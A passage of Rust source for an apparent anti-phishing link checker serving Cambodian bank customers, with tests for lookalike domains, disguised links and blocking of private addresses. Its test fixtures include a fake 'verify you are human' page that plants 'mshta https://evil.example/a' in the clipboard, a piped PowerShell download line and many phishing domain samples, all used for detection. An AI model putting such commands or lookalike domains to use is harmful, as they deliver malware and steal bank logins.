    program_in_path(url).is_some() || !url_signals(url).is_empty()
}

fn is_new_domain(age_days: Option<i64>) -> bool {
    age_days.is_some_and(|days| days < NEW_DOMAIN_DAYS)
}

/// Telegram's own links for adding a proxy or opening an account do the same as their t.me form.
fn telegram_link(link: &str) -> Option<Url> {
    let link = link
        .strip_prefix("tg://")
        .or_else(|| link.strip_prefix("tg:"))?;
    if link.starts_with("proxy?") || link.starts_with("socks?") {
        return Url::parse(&format!("https://t.me/{link}")).ok();
    }
    let (_, query) = link.split_once('?').filter(|(to, _)| *to == "resolve")?;
    let (_, name) =
        url::form_urlencoded::parse(query.as_bytes()).find(|(key, _)| key == "domain")?;
    let is_name = name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
    (is_name && !name.is_empty()).then(|| Url::parse(&format!("https://t.me/{name}")).ok())?
}

/// Where a redirect into the Telegram app leads. The code of a login is left out, so it can't
/// reach the lookups or the reply.
fn telegram_redirect(to: &Url) -> Option<Url> {
    match khqr::is_telegram_login(to.as_str()) {
        true => Url::parse(TELEGRAM_LOGIN).ok(),
        false => telegram_link(to.as_str()),
    }
}

pub fn parse_http_url(text: &str) -> Option<Url> {
    let text = text.trim();
    if let Some(link) = telegram_link(text) {
        return Some(link);
    }
    Url::parse(text)
        .ok()
        .filter(|url| matches!(url.scheme(), "http" | "https") && url.host().is_some())
}

pub fn lookalike_signals(host: &str) -> Vec<Signal> {
    if sites::identify(host).is_some_and(|site| site.kind != Kind::Hosting) {
        return Vec::new();
    }

    let mut signals = Vec::new();
    if host.split('.').any(|label| label.starts_with("xn--")) {
        signals.push(Signal::Punycode);
    }

    let tokens: Vec<&str> = host.split(['.', '-']).collect();
    let suffix = psl::suffix_str(host).unwrap_or_default();
    let labels: Vec<&str> = host
        .strip_suffix(suffix)
        .unwrap_or(host)
        .split('.')
        .filter(|label| !label.is_empty())
        .collect();
    if let Some(brand) = BRANDS
        .iter()
        .find(|brand| imitates(brand, &tokens, &labels))
    {
        signals.push(Signal::Lookalike(brand.name));
    } else if poses_as_government(&labels, suffix)
        || host.contains("cambodia")
            && GOVERNMENT_SERVICES
                .iter()
                .any(|service| host.contains(service))
    {
        signals.push(Signal::Lookalike(GOVERNMENT));
    }
    signals
}

/// "gov", "gov-kh" or "go-kh" in a name that no government gives out.
fn poses_as_government(labels: &[&str], suffix: &str) -> bool {
    let (kind, country) = (suffix.split('.').next(), suffix.rsplit('.').next());
    if matches!(kind, Some("gov" | "go")) {
        return false;
    }
    // gov.si is Slovenia's own site, but anyone could buy gov.cc.
    let is_countrys = country.is_some_and(|country| {
        country.len() == 2 && country != "kh" && !FREELY_SOLD.contains(&country)
    });
    let labels = match labels {
        [rest @ .., "gov"] if is_countrys => rest,
        _ => labels,
    };
    labels.iter().any(|label| {
        let parts: Vec<&str> = label.split('-').collect();
        parts.contains(&"gov") || parts.windows(2).any(|pair| pair == ["go", "kh"])
    })
}

fn imitates(brand: &Brand, tokens: &[&str], labels: &[&str]) -> bool {
    tokens.iter().any(|token| brand.tokens.contains(token))
        || labels.iter().any(|label| label_imitates(brand, label))
}

fn label_imitates(brand: &Brand, label: &str) -> bool {
    let label = label.replace('-', "");
    let label = label.as_str();
    let brand_then_banking_word = |token: &&str| {
        label
            .strip_prefix(*token)
            .is_some_and(|rest| BANKING_WORDS.iter().any(|word| rest.contains(word)))
    };

    // Plural squats (canadias.com); short names are left out, since wings.com is a word.
    let plural = |token: &&str| {
        token.len() >= 6
            && label
                .strip_suffix('s')
                .is_some_and(|singular| singular == *token)
    };

    brand.stems.iter().any(|stem| label.contains(stem))
        || brand.tokens.iter().any(brand_then_banking_word)
        || brand.tokens.iter().any(plural)
        || brand
            .misspelled
            .iter()
            .any(|name| starts_with_misspelling(label, name))
}

fn starts_with_misspelling(label: &str, name: &str) -> bool {
    let (Some(start), Some(name_start)) = (label.get(..2), name.get(..2)) else {
        return false;
    };
    let same_start = start == name_start || start.chars().rev().eq(name_start.chars());
    let max_edits = if name.len() <= 6 { 1 } else { 2 };
    same_start
        && (name.len() - 2..=name.len() + 2)
            .filter_map(|len| label.get(..len))
            .any(|prefix| strsim::damerau_levenshtein(prefix, name) <= max_edits)
}

fn is_fetchable(url: &Url) -> bool {
    matches!(url.scheme(), "http" | "https")
        && match url.host() {
            Some(Host::Domain(_)) => true,
            Some(Host::Ipv4(ip)) => is_public(ip.into()),
            Some(Host::Ipv6(ip)) => is_public(ip.into()),
            None => false,
        }
}

fn is_public(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(ip) => is_public_v4(ip),
        IpAddr::V6(ip) => {
            if let Some(v4) = ip.to_ipv4() {
                return is_public_v4(v4);
            }
            let [first, second, third, ..] = ip.segments();
            let translated = matches!(ip.segments(), [0, 0, 0, 0, 0xffff, 0, ..]);
            // A network picks where in 64:ff9b:1::/48 the IPv4 address goes.
            if (first, second, third) == (0x64, 0xff9b, 1) {
                return false;
            }
            if translated || (first == 0x64 && second == 0xff9b) {
                let [.., a, b, c, d] = ip.octets();
                return is_public_v4(Ipv4Addr::new(a, b, c, d));
            }
            !(ip.is_loopback()
                || ip.is_unspecified()
                || ip.is_multicast()
                || ip.is_unique_local()
                || ip.is_unicast_link_local()
                // Old tunnels and local ranges, which can lead into a private network.
                || first == 0x2002
                || (0xfec0..0xff00).contains(&first)
                || (first == 0x2001 && matches!(second, 0 | 0x0db8)))
        }
    }
}

fn is_public_v4(ip: Ipv4Addr) -> bool {
    let [a, b, c, _] = ip.octets();
    !(ip.is_private()
        || ip.is_loopback()
        || ip.is_link_local()
        || ip.is_unspecified()
        || ip.is_broadcast()
        || ip.is_documentation()
        || ip.is_multicast()
        || a == 0
        || (a == 192 && b == 0 && c == 0)
        || (a == 100 && (64..128).contains(&b))
        || (a == 198 && (b == 18 || b == 19))
        || a >= 240)
}

struct PublicOnly;

impl Resolve for PublicOnly {
    fn resolve(&self, name: Name) -> Resolving {
        Box::pin(async move {
            let addrs: Vec<SocketAddr> = tokio::net::lookup_host((name.as_str(), 0))
                .await?
                .filter(|addr| is_public(addr.ip()))
                .collect();
            if addrs.is_empty() {
                return Err("no public address".into());
            }
            Ok(Box::new(addrs.into_iter()) as Addrs)
        })
    }
}

fn parse_rdap_bootstrap(body: &[u8]) -> Option<HashMap<String, Url>> {
    let bootstrap: Value = serde_json::from_slice(body).ok()?;
    let mut servers = HashMap::new();
    for service in bootstrap["services"].as_array()? {
        let (Some(tlds), Some(bases)) = (service[0].as_array(), service[1].as_array()) else {
            continue;
        };
        let Some(base) = bases
            .iter()
            .filter_map(Value::as_str)
            .find(|base| base.starts_with("https://"))
        else {
            continue;
        };
        let with_slash = if base.ends_with('/') {
            base.to_owned()
        } else {
            format!("{base}/")
        };
        let Ok(base) = Url::parse(&with_slash) else {
            continue;
        };
        for tld in tlds.iter().filter_map(Value::as_str) {
            servers.insert(tld.to_ascii_lowercase(), base.clone());
        }
    }
    Some(servers)
}

fn registration_date(body: &[u8]) -> Option<DateTime<Utc>> {
    let rdap: Value = serde_json::from_slice(body).ok()?;
    rdap["events"]
        .as_array()?
        .iter()
        .find(|event| event["eventAction"] == "registration")?["eventDate"]
        .as_str()?
        .parse()
        .ok()
}

#[cfg(test)]
mod tests {
    #[test]
    fn links_to_programs_are_downloads() {
        let path = |url: &str| program_in_path(&Url::parse(url).unwrap());
        assert_eq!(
            path("https://files.example/ABA%20Mobile.apk"),
            Some(FileKind::AndroidApp)
        );
        assert_eq!(
            path("https://x.example/setup.EXE?v=2"),
            Some(FileKind::WindowsProgram)
        );
        assert_eq!(
            path("https://x.example/TestFlight.mobileconfig"),
            Some(FileKind::IosProfile)
        );
        assert_eq!(
            path("https://x.example/salary.pyzw"),
            Some(FileKind::Script)
        );
        assert_eq!(
            path("https://x.example/office.rdp"),
            Some(FileKind::RemoteDesktop)
        );
        assert_eq!(path("https://x.example/site.com"), None);
        assert_eq!(path("https://x.example/app.js"), None);
        assert_eq!(path("https://x.example/"), None);
    }

    use std::sync::atomic::{AtomicUsize, Ordering};

    use super::*;

    fn found(url: &str) -> Vec<Signal> {
        url_signals(&Url::parse(url).unwrap())
    }

    #[test]
    fn links_that_hide_where_they_go_are_flagged() {
        for (url, signal) in [
            (
                "https://ababank.com@evil.example/login",
                Signal::DisguisedLink,
            ),
            ("http://45.12.3.4/aba", Signal::BareAddress),
            ("http://[2606:4700::1111]/", Signal::BareAddress),
            ("https://blue-cat.trycloudflare.com/", Signal::TemporarySite),
            ("https://1a2b.ngrok-free.app/login", Signal::TemporarySite),
            (
                "https://t.me/proxy?server=1.example&port=443",
                Signal::TelegramProxy,
            ),
            ("https://t.me/socks?server=1.example", Signal::TelegramProxy),
        ] {
            assert_eq!(found(url), [signal], "{url}");
        }
        for url in [
            "https://www.ababank.com/",
            "http://192.168.1.1/",
            "https://t.me/proxynews",
            "https://trycloudflare.com/",
            "https://sokha@example.com/",
        ] {
            assert_eq!(found(url), [], "{url}");
        }
    }

    #[tokio::test]
    async fn link_tricks_reach_the_check_without_a_visit() {
        let url = Url::parse("http://ababank.com@45.12.3.4/login").unwrap();
        let check = LinkChecker::new()
            .unwrap()
            .check_without_visiting(url)
            .await;
        assert_eq!(check.signals, [Signal::DisguisedLink, Signal::BareAddress]);
    }

    #[test]
    fn a_shown_address_must_match_where_the_link_goes() {
        let hides = |shown: &str, real: &str| shows_other_site(shown, &Url::parse(real).unwrap());
        assert!(hides(
            "https://www.ababank.com/promo",
            "https://evil.example/x"
        ));
        assert!(hides("ababank.com", "https://t.me/somebody"));
        assert!(!hides("https://ababank.com", "https://www.ababank.com/en"));
        assert!(!hides("Click here", "https://evil.example/x"));
        assert!(!hides("setup.zip", "https://github.com/a/b"));
        assert!(!hides("facebook.com", "https://fb.com/page"));
    }

    #[test]
    fn pages_that_tell_you_to_paste_a_command_are_flagged() {
        let page = "<h1>Verify you are human</h1><li>Press <b>Win</b> + <b>R</b></li>
            <li>Press <b>Ctrl</b> + <b>V</b></li><li>Press Enter</li>";
        assert_eq!(html_signals(page), [Signal::PasteCommand]);
        assert!(html_signals("<p>Press Ctrl + V to paste your text</p>").is_empty());
    }

    #[test]
    fn tutorials_about_commands_are_not_flagged() {
        let filler = "<p>More about the registry.</p>".repeat(20);
        for page in [
            format!("<p>Press Windows + R, type regedit.</p>{filler}<p>Paste the key here.</p>"),
            "<pre>powershell -c \"irm get.scoop.sh | iex\"</pre>".to_owned(),
            "<p>Press Win+R, then paste the path with Ctrl+V.</p>".to_owned(),
        ] {
            assert!(html_signals(&page).is_empty(), "{page}");
        }
        let hidden = r#"<p>I'm not a robot</p><script>navigator.clipboard.writeText("mshta https://evil.example/a")</script>"#;
        assert_eq!(html_signals(hidden), [Signal::PasteCommand]);
    }

    #[tokio::test]
    async fn redirect_links_of_big_sites_are_judged_by_where_they_go() {
        let checker = LinkChecker::new().unwrap();
        for url in [
            "https://www.google.com/url?q=https://ababank-verify.top/login&sa=D",
            "https://l.facebook.com/l.php?u=https%3A%2F%2Fababank-verify.top%2F",
            "https://www.youtube.com/redirect?q=https%3A%2F%2Fababank-verify.top",
            "https://www.google.com/amp/s/ababank-verify.top/login",
        ] {
            let check = checker
                .check_without_visiting(Url::parse(url).unwrap())
                .await;
            assert_eq!(check.signals, [Signal::Lookalike("ABA")], "{url}");
            let Subject::Link(link) = check.subject else {
                panic!()
            };
            assert_eq!(link.redirected_to.as_deref(), Some("ababank-verify.top"));
        }
        for url in [
            "https://www.google.com/search?q=https://ababank-verify.top",
            "https://www.google.com/url?q=https://www.ababank.com/en",
        ] {
            let check = checker
                .check_without_visiting(Url::parse(url).unwrap())
                .await;
            assert!(check.signals.is_empty(), "{url}");
        }
    }

    #[test]
    fn programs_are_found_in_queries_and_before_a_last_slash() {
        let kind = |url: &str| program_in_path(&Url::parse(url).unwrap());
        for url in [
            "https://evil.example/dl/ABA.apk/",
            "https://evil.example/get?file=ABA.apk",
            "https://evil.example/get?id=1&filename=ABA%20Mobile.apk",
        ] {
            assert_eq!(kind(url), Some(FileKind::AndroidApp), "{url}");
        }
        assert_eq!(kind("https://example.com/search?q=setup.exe"), None);
    }

    #[tokio::test]
    async fn sites_that_refuse_head_still_show_their_redirect() {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        let server = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url = Url::parse(&format!("http://{}/", server.local_addr().unwrap())).unwrap();
        tokio::spawn(async move {
            while let Ok((mut socket, _)) = server.accept().await {
                let mut request = [0; 1024];
                let read = socket.read(&mut request).await.unwrap_or(0);
                let answer = match request[..read].starts_with(b"HEAD") {
                    true => "HTTP/1.1 405 No\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                    false => {
                        "HTTP/1.1 302 Found\r\nLocation: https://evil.example/\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                    }
                };
                let _ = socket.write_all(answer.as_bytes()).await;
            }
        });
        let http = Client::builder()
            .redirect(redirect::Policy::none())
            .no_proxy()
            .build()
            .unwrap();
        let next = next_hop(&http, &url).await;
        assert_eq!(next.unwrap().as_str(), "https://evil.example/");
    }

    #[test]
    fn downloads_are_named_by_their_headers() {
        let kind = |mime: &str, disposition: &str| downloaded(mime, disposition);
        let octets = "application/octet-stream";
        assert_eq!(
            kind(octets, "attachment; filename=\"ABA Mobile.apk\""),
            Some(FileKind::AndroidApp)
        );
        assert_eq!(
            kind(octets, "attachment; filename*=UTF-8''salary.exe"),
            Some(FileKind::WindowsProgram)
        );
        assert_eq!(
            kind("application/vnd.android.package-archive", ""),
            Some(FileKind::AndroidApp)
        );
        assert_eq!(kind("application/pdf", "inline; filename=a.pdf"), None);
        assert_eq!(kind("text/html", ""), None);
    }

    #[test]
    fn private_and_special_addresses_are_blocked() {
        for ip in [
            "10.0.0.1",
            "127.0.0.1",
            "169.254.169.254",
            "172.16.0.1",
            "192.168.1.1",
            "100.64.0.1",
            "0.0.0.0",
            "255.255.255.255",
            "::1",
            "::",
            "fe80::1",
            "fc00::1",
            "::ffff:127.0.0.1",
            "64:ff9b::a00:1",
            "::ffff:0:7f00:1",
            "::ffff:0:192.168.1.1",
            "64:ff9b:1::7f00:1",
            "64:ff9b:1:a00:0:100::",
            "64:ff9b:1:a00:1:808:808:808",
            "64:ff9b:1:ffff:ffff:ffff:808:808",
            "2002:7f00:1::1",
            "2002:808:808::1",
            "2001::1",
            "2001:0:808:808::1",
            "fec0::1",
            "feff::1",
            "192.0.0.1",
            "192.0.0.171",
            "::ffff:192.0.0.8",
        ] {
            assert!(!is_public(ip.parse().unwrap()), "{ip}");
        }
        for ip in [
            "8.8.8.8",
            "1.1.1.1",
            "192.0.1.1",
            "64:ff9b::808:808",
            "::ffff:0:808:808",
            "2606:4700:4700::1111",
            "2001:4860:4860::8888",
        ] {
            assert!(is_public(ip.parse().unwrap()), "{ip}");
        }
    }

    #[test]
    fn official_and_unrelated_domains_are_not_lookalikes() {
        for host in [
            "ababank.com",
            "www.ababank.com",
            "link.payway.com.kh",
            "www.acledabank.com.kh",
            "www.wingbank.com.kh",
            "bakong.nbc.gov.kh",
            "www.mef.gov.kh",
            "google.com",
            "t.me",
            "facebook.com",
            "khmertimeskh.com",
            "abacus.com",
            "alabama.gov",
            "wingstop.com",
            "bangkokbank.com",
            "canadiabank.com.kh",
            "bankofamerica.com",
            "asiabank.com",
            "advancebooks.com",
            "princebank.com.kh",
            "sathapana.com.kh",
            "ppcbank.com.kh",
            "chipmongbank.com",
            "sabay.com.kh",
            "freshnewsasia.com",
            "smart.com.kh",
            "bakingclub.com",
            "acledainternetbank.com.kh",
            "acledabankmb.com.kh",
            "acledasecurities.com.kh",
            "acledabank.com.la",
            "bakong.acledabank.com.kh",
            "bakong.maybank2u.com.kh",
            "bakong.icbc.com.kh",
            "bakong.cimbcambodia.com",
            "web.telegram.org",
            "t.me",
            "arrival.gov.kh",
            "hatthabank.com",
            "kbprasacbank.com.kh",
            "academy.com",
            "accenture.com",
            "acer.com",
            "canadiantire.com",
            "chipmong.com",
            "telegraph.co.uk",
            "www.cellcard.com.kh",
            "metfone.com.kh",
            "www.truemoney.com.kh",
            "truemoney.com",
            "smartphone.com",
        ] {
            assert!(lookalike_signals(host).is_empty(), "{host}");
        }
    }

    #[test]
    fn gov_outside_a_governments_address_is_a_lookalike() {
        let missed: Vec<_> = [
            "parking-gov.example",
            "gov-parking.example",
            "id.parking-gov.example",
            "gov.parking.example",
            "parking.gov.example",
            "gov.example",
            "www.my-gov-id.example",
            "parking-gov.top",
            "parking-gov.com",
            "parking-gov.com.kh",
            "gov.com.kh",
            "parking-gov.vercel.app",
            "parking.gov.cc",
            "parking.gov.tk",
            "www.gov.kh.parking.example",
            "gov.uk.parking.example",
            "parking.gov-kh.example",
            "kh-gov.example",
            "go-kh.example",
            "parking.go-kh.example",
            "parking-go-kh.example",
        ]
        .into_iter()
        .filter(|host| lookalike_signals(host) != [Signal::Lookalike(GOVERNMENT)])
        .collect();
        assert!(missed.is_empty(), "{missed:#?}");
        let flagged: Vec<_> = [
            "gov.uk",
            "www.gov.uk",
            "www.tax.service.gov.uk",
            "rd.go.th",
            "www.pajak.go.id",
            "www.e-gov.go.jp",
            "my-gov.gov.au",
            "alabama.gov",
            "www.usa.gov",
            "kh.usembassy.gov",
            "travel.gov.vn",
            "www.gov.sg",
            "go.gov.sg",
            "gov.si",
            "www.gov.ro",
            "www2.gov.bc.ca",
            "www.gov.scot",
            "tax.gov.kh",
            "govtech.com",
            "opengov.com",
            "governor.example",
            "gove.example",
            "lets-go.example",
            "go-khmer.example",
            "go.kh.example",
            "tango-kh.example",
        ]
        .into_iter()
        .filter(|host| !lookalike_signals(host).is_empty())
        .collect();
        assert!(flagged.is_empty(), "{flagged:#?}");
    }

    #[test]
    fn phishing_domains_published_by_banks_are_lookalikes() {
        let cases = [
            ("ababkonline.com", "ABA"),
            ("ababnkonline.com", "ABA"),
            ("babbank.com", "ABA"),
            ("ababakn.com", "ABA"),
            ("ababnk.com", "ABA"),
            ("abacamb.com", "ABA"),
            ("ababcambodia.org", "ABA"),
            ("ababankonline.com", "ABA"),
            ("advancebankasia.com", "ABA"),
            ("advancedbankasia.com", "ABA"),
            ("ababankofasla.xyz", "ABA"),
            ("aba-verify.com", "ABA"),
            ("ababank.com.secure-login.top", "ABA"),
            ("acledab.com.cam", "ACLEDA"),
            ("acledabnk.com", "ACLEDA"),
            ("wingbank-online.com", "Wing"),
            ("wingapp.xyz", "Wing"),
            ("bakong-khqr.site", "Bakong"),
            ("gov-kh.site", GOVERNMENT),
            ("ababkonline.web.app", "ABA"),
            ("theababank.com", "ABA"),
            ("myababank.com", "ABA"),
            ("acle-da.com", "ACLEDA"),
            ("kh.bank.aceldaa.com", "ACLEDA"),
            ("acledainternetbank.com", "ACLEDA"),
            ("wingbank-lucky-gift.com", "Wing"),
            ("vattanaccommercialbank.com", "Vattanac"),
            ("chipmongcommercialbank.com", "Chip Mong"),
            ("hatthabanks.com", "Hattha"),
            ("sathapanabank.com", "Sathapana"),
            ("telegrams.org-web.net", "Telegram"),
            ("cambodia-e-arrival.com", GOVERNMENT),
            ("cambodiaimmigration.org", GOVERNMENT),
            ("cellcard-gift.com", "Cellcard"),
            ("metfone-topup.xyz", "Metfone"),
            ("smartaxiata-reward.com", "Smart"),
            ("truemoneykh.online", "TrueMoney"),
        ];
        for (host, brand) in cases {
            assert_eq!(
                lookalike_signals(host),
                [Signal::Lookalike(brand)],
                "{host}"
            );
        }
    }

    #[test]
    fn reads_title_site_name_and_password_fields() {
        let page = parse_page(
            r#"<html><head><title>
              ABA Bank &amp; Login </title><meta content="ABA" property="og:site_name">
              <meta property="og:title" content="Designer Gang"></head>
              <form><input name=p type="password"></form>"#,
        );
        assert_eq!(page.title.as_deref(), Some("ABA Bank & Login"));
        assert_eq!(page.site_name.as_deref(), Some("ABA"));
        assert_eq!(page.og_title.as_deref(), Some("Designer Gang"));
        assert!(page.asks_password);
        assert_eq!(parse_page("<p>hello</p>"), Page::default());
    }

    #[test]
    fn pages_naming_a_bank_are_brand_claims() {
        assert_eq!(claimed_brand("ABA Bank - Online Login"), Some("ABA"));
        assert_eq!(claimed_brand("ACLEDA ToanChet"), Some("ACLEDA"));
        assert_eq!(
            claimed_brand("Wing Bank | Verify your account"),
            Some("Wing")
        );
        assert_eq!(claimed_brand("Wingstop Chicken Wings"), None);
        assert_eq!(claimed_brand("Wing Stop"), None);
        assert_eq!(claimed_brand("My travel blog"), None);
        let page = Page {
            title: Some("ABA Bank Login".to_owned()),
            asks_password: true,
            ..Page::default()
        };
        assert_eq!(
            page_signals(&page, &[]),
            [Signal::BrandClaim("ABA"), Signal::PasswordPage]
        );
        assert_eq!(
            page_signals(&page, &[Signal::Lookalike("ABA")]),
            [Signal::PasswordPage]
        );
    }

    #[test]
    fn support_style_usernames_with_a_bank_name_are_impersonation() {
        for (name, brand) in [
            ("ABA_Support_KH", "ABA"),
            ("acleda_help", "ACLEDA"),
            ("WingBankService", "Wing"),
            ("telegram_support", "Telegram"),
        ] {
            assert_eq!(impersonated_brand(name), Some(brand), "{name}");
        }
        for name in [
            "ABABankOfficial",
            "telegram",
            "CheckSen_bot",
            "sokdara_help",
            "abacus_team",
        ] {
            assert_eq!(impersonated_brand(name), None, "{name}");
        }
    }

    #[test]
    fn names_that_copy_checksen_are_impersonation() {
        for name in [
            "CheckSen_help_bot",
            "checksen",
            "Check_Sen_bot",
            "CheckSenbot",
            "CheckSen_b0t",
            "Ch3ck53n_bot",
            "my_checksen",
            "cheksen",
            "Cheksen_bot",
            "CheckSenAlerts_kh",
        ] {
            assert!(copies_checksen(name, None), "{name}");
            for link in [
                format!("https://t.me/{name}?start=quiz"),
                format!("https://telegram.me/{name}"),
            ] {
                let signals = url_signals(&Url::parse(&link).unwrap());
                assert_eq!(signals, [Signal::ImpersonatedAccount("CheckSen")], "{link}");
            }
        }
        for name in [
            "CheckSen_bot",
            "checksen_BOT",
            "CheckSenAlerts",
            "checksum_bot",
            "sencheck",
            "sokdara",
        ] {
            assert!(!copies_checksen(name, None), "{name}");
            let link = Url::parse(&format!("https://t.me/{name}")).unwrap();
            assert!(url_signals(&link).is_empty(), "{name}");
        }
        let other = Url::parse("https://example.com/CheckSen_help_bot").unwrap();
        assert!(url_signals(&other).is_empty());
        // The name Telegram gives this bot, when it isn't the usual one.
        assert!(copies_checksen("CheckSen_test_bot", None));
        assert!(!copies_checksen(
            "CheckSen_test_bot",
            Some("checksen_Test_bot")
        ));
        assert!(!copies_checksen("CheckSen_bot", Some("CheckSen_test_bot")));
    }

    #[test]
    fn the_name_telegram_gives_the_bot_is_its_own() {
        let name = "CheckSen_staging_bot";
        assert!(is_copycat(name) && !is_own_account(name));
        set_own_bot(name);
        assert!(!is_copycat(name) && is_own_account("checksen_STAGING_bot"));
        assert_eq!(copied_brand(name), None);
        let link = Url::parse(&format!("https://t.me/{name}")).unwrap();
        assert!(url_signals(&link).is_empty());
        // The usual names stay its own, and other copies stay copies.
        assert!(!is_copycat("CheckSen_bot") && !is_copycat("CheckSenAlerts"));
        assert!(is_copycat("CheckSen_help_bot"));
    }

    #[test]
    fn unknown_domain_age_is_never_new() {
        assert!(!is_new_domain(None));
        assert!(is_new_domain(Some(3)));
        assert!(!is_new_domain(Some(400)));
    }

    #[test]
    fn plural_squats_of_long_brand_names_are_lookalikes() {
        assert_eq!(
            lookalike_signals("canadias.com"),
            [Signal::Lookalike("Canadia")]
        );
        assert!(lookalike_signals("wings.com").is_empty());
        assert!(lookalike_signals("canada.ca").is_empty());
        assert!(lookalike_signals("canadiabank.com.kh").is_empty());
    }

    #[test]
    fn punycode_is_flagged() {
        assert!(lookalike_signals("xn--bkong-5ua.com").contains(&Signal::Punycode));
    }

    #[test]
    fn only_explicit_http_urls_are_parsed() {
        assert!(parse_http_url("https://bit.ly/abc").is_some());
        assert!(parse_http_url("HTTP://example.com").is_some());
        assert!(parse_http_url("ftp://example.com").is_none());
        assert!(parse_http_url("example.com").is_none());
        assert!(parse_http_url("00020101021229180014jonhsmith@nbcq5204").is_none());
    }

    #[tokio::test]
    async fn loopback_links_are_never_fetched() {
        let checker = LinkChecker::new().unwrap();
        let url = parse_http_url("http://127.0.0.1:9/").unwrap();
        let outside = checker.outside.as_ref().unwrap();
        let chain = outside
            .follow_redirects(url.clone(), Instant::now() + REDIRECT_BUDGET)
            .await;
        assert_eq!(chain, [url]);
    }

    /// Finds no names but counts them, since looking one up already tells someone.
    struct Counts(Arc<AtomicUsize>);

    impl Resolve for Counts {
        fn resolve(&self, _: Name) -> Resolving {
            self.0.fetch_add(1, Ordering::Relaxed);
            Box::pin(async { Err("not in tests".into()) })
        }
    }

    #[tokio::test]
    async fn offline_checks_use_only_the_link_itself() {
        let asked = Arc::new(AtomicUsize::new(0));
        let client = || {
            Client::builder()
                .no_proxy()
                .dns_resolver(Arc::new(Counts(asked.clone())))
                .build()
                .unwrap()
        };
        let with_lookups = |checker: LinkChecker| {
            checker
                .with_safe_browsing(Some(SafeBrowsing::with_client_for_tests(client())))
                .with_abusech(Some(Arc::new(AbuseCh::with_client_for_tests(client()))))
        };
        let offline = with_lookups(LinkChecker::offline().unwrap());
        // An address needs no name looked up, so this is what stops links like the third one.
        assert!(offline.outside.is_none());
        let fake = "https://ababank-verify.top/login?token=s3cret";
        for (url, signals, end) in [
            (fake, vec![Signal::Lookalike("ABA")], None),
            (
                "https://l.facebook.com/l.php?u=https%3A%2F%2Fababank-verify.top%2F",
                vec![Signal::Lookalike("ABA")],
                Some("ababank-verify.top"),
            ),
            ("http://45.12.3.4/login", vec![Signal::BareAddress], None),
            (
                "https://evil.example/dl/ABA.apk",
                vec![Signal::DownloadsProgram(FileKind::AndroidApp)],
                None,
            ),
            ("https://www.ababank.com/en", vec![], None),
        ] {
            let url = Url::parse(url).unwrap();
            let (read, text) = offline.check_and_read(url.clone()).await;
            assert!(text.is_none());
            for (check, in_file) in [
                (read, false),
                (offline.check(url.clone()).await, false),
                (offline.check_without_visiting(url.clone()).await, true),
            ] {
                assert_eq!(check.signals, signals, "{url}");
                let Subject::Link(link) = check.subject else {
                    panic!("expected a link");
                };
                assert_eq!(link.redirected_to.as_deref(), end, "{url}");
                assert_eq!((link.age_days, link.title), (None, None), "{url}");
                assert_eq!(link.in_file, in_file, "{url}");
                assert_eq!(
                    link.site.is_some(),
                    url.host_str() == Some("www.ababank.com")
                );
            }
        }
        assert_eq!(asked.load(Ordering::Relaxed), 0);

        // The redirect, the page, its age, Safe Browsing and URLhaus.
        let online = LinkChecker::with_resolver_for_tests(Counts(asked.clone())).unwrap();
        with_lookups(online).check(Url::parse(fake).unwrap()).await;
        assert_eq!(asked.load(Ordering::Relaxed), 5);
    }

    #[tokio::test]
    #[ignore = "uses the network"]
    async fn live_official_bank_link() {
        let checker = LinkChecker::new().unwrap();
        let check = checker
            .check(parse_http_url("http://ababank.com").unwrap())
            .await;
        assert!(check.signals.is_empty(), "{:?}", check.signals);
        let Subject::Link(info) = check.subject else {
            panic!("expected a link");
        };
        assert_eq!(info.redirected_to.as_deref(), Some("www.ababank.com"));
        assert!(info.age_days.is_some_and(|days| days > 365 * 20));
    }

    #[test]
    fn parses_rdap_bootstrap_and_registration_date() {
        let bootstrap = br#"{"services": [[["com", "net"], ["http://rdap.example/", "https://rdap.example/v1"]]]}"#;
        let servers = parse_rdap_bootstrap(bootstrap).unwrap();
        assert_eq!(servers["com"].as_str(), "https://rdap.example/v1/");

        let rdap = br#"{"events": [{"eventAction": "last changed", "eventDate": "2025-01-01T00:00:00Z"}, {"eventAction": "registration", "eventDate": "2004-05-25T09:52:16Z"}]}"#;
        assert_eq!(
            registration_date(rdap).unwrap().to_rfc3339(),
            "2004-05-25T09:52:16+00:00"
        );
    }
}
